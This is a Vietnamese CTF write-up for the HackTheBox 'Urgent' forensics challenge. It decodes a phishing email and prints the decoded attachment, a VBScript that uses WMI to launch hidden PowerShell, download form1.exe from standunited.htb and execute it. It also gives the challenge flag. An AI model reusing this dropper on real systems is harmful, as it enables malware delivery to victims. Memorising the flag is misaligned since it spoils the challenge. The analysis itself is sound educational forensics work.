---
title: "Urgent"
description: "In the midst of Cybercity's \"Fray,\" a phishing attack targets its factions, sparking chaos. As they decode the email, cyber sleuths race to trace its source, under a tight deadline. Their mission: unmask the attacker and restore order to the city..."
pubDate: 2026-03-23
lang: vi
category: writeup
ctf: "HTB Forensics"
difficulty: "Very Easy"
tags:
  - "Writeup"
  - "Forensics"
  - "HTB"
  - "VeryEasy"
cover: "/images/covers/htb.jpg"
---

## 1. Scenario
* **Given:** một file tên `Urgent Faction Recruitment Opportunity - Join Forces Against KORP™ Tyranny.eml`
* **Description:** Giữa lòng "Fray" của Cybercity, một chiến dịch phishing nhắm vào các phe phái đã gây ra sự hỗn loạn. Khi giải mã bức email, các thám tử mạng phải chạy đua với thời gian để truy vết nguồn gốc của nó. Nhiệm vụ của họ: vạch trần attacker và khôi phục trật tự cho thành phố. Trên những con phố rực ánh đèn neon, cuộc chiến vì công lý mạng bắt đầu, quyết định vận mệnh của các phe phái.
* **Hints:**   
    * Không có gợi ý

## 2. Investigation
### SUSPICIOUS ATTACHMENT
Đầu tiên, ta cần biết file `.eml` là định dạng file dùng để lưu trữ từng email riêng lẻ, bao gồm tiêu đề (subject), người gửi (sender), nội dung (body) và tệp đính kèm (attachments).

Mình dùng lệnh này để copy nội dung của email sang một file `.txt`:
```bash
cp 'Urgent Faction Recruitment Opportunity - Join Forces Against KORP™ Tyranny.eml' test.txt
```

Nội dung bên trong trông như sau:

![](/images/posts/urgent/2026-03-23_14-07.png)

Ta có thể thấy rõ `subject`, `sender`, `date`, `attachments`, ... như mình đã nhắc ở trên.
Phần body là một chuỗi b64, decode ra ta được:

```
Dear Fellow Faction Leader,

I hope this message reaches you in good stead amidst the chaos of The Fray. I write to you with an offer of alliance and resistance against the oppressive regime of KORP™.

It has come to my attention that KORP™, under the guise of facilitating The Fray, seeks to maintain its stranglehold over our society. They manipulate and exploit factions for their own gain, while suppressing dissent and innovation.

But we refuse to be pawns in their game any longer. We are assembling a coalition of like-minded factions, united in our desire to challenge KORP™'s dominance and usher in a new era of freedom and equality.

Your faction has been specifically chosen for its potential to contribute to our cause. Together, we possess the skills, resources, and determination to defy KORP™'s tyranny and emerge victorious.

Join us in solidarity against our common oppressor. Together, we can dismantle the structures of power that seek to control us and pave the way for a brighter future.

Reply to this message if you share our vision and are willing to take a stand against KORP™. Together, we will be unstoppable. Please find our online form attached.

In solidarity,

Anonymous member
Leader of the Resistance
```

Trông giống một email tuyển dụng, tuy nhiên mình để ý dòng này: `Please find our online form attached.`, và bên dưới chính là biểu mẫu online được nhắc tới:

![](/images/posts/urgent/2026-03-23_14-17.png)

Lại là một chuỗi base64, dùng CyberChef thì nó ra một chuỗi hex, kết hợp cả 2 bước lại thì mình thu được:

![](/images/posts/urgent/2026-03-23_14-19.png)

Biểu mẫu này thực chất là một chương trình độc hại, khi mở ra nó sẽ hiển thị lỗi `404 - Not Found`, nhưng thủ phạm thực sự lại là hàm chạy ẩn dưới terminal này:

```bash
Sub window_onload
	const impersonation = 3
	Const HIDDEN_WINDOW = 12
	Set Locator = CreateObject("WbemScripting.SWbemLocator")
	Set Service = Locator.ConnectServer()
	Service.Security_.ImpersonationLevel=impersonation
	Set objStartup = Service.Get("Win32_ProcessStartup")
	Set objConfig = objStartup.SpawnInstance_
	Set Process = Service.Get("Win32_Process")
	Error = Process.Create("cmd.exe /c powershell.exe -windowstyle hidden (New-Object System.Net.WebClient).DownloadFile('https://standunited.htb/online/forms/form1.exe','%appdata%\form1.exe');Start-Process '%appdata%\form1.exe';$flag='HTB{4n0th3r_d4y_4n0th3r_ph1shi1ng_4tt3mpT}", null, objConfig, intProcessID)
	window.close()
end sub
```

Kẻ tấn công dùng `Set Process = Service.Get("Win32_Process")` để bypass `Windows Defender`. Tham số `-windowstyle hidden` dùng để ẩn cửa sổ terminal khi chạy file. Sau đó kẻ tấn công tải file `form1.exe` từ URL `https://standunited.htb/online/forms` về `AppData` rồi dùng `Start-Process` để chạy file.

Bài này cho thấy bạn cần phải cẩn thận với các tệp đính kèm trong những email đáng ngờ.
Btw flag được hardcode ngay trong lệnh `$flag='HTB{4n0th3r_d4y_4n0th3r_ph1shi1ng_4tt3mpT}`

## 3. Solution
1. **Kết quả:** Flag là `HTB{4n0th3r_d4y_4n0th3r_ph1shi1ng_4tt3mpT}`
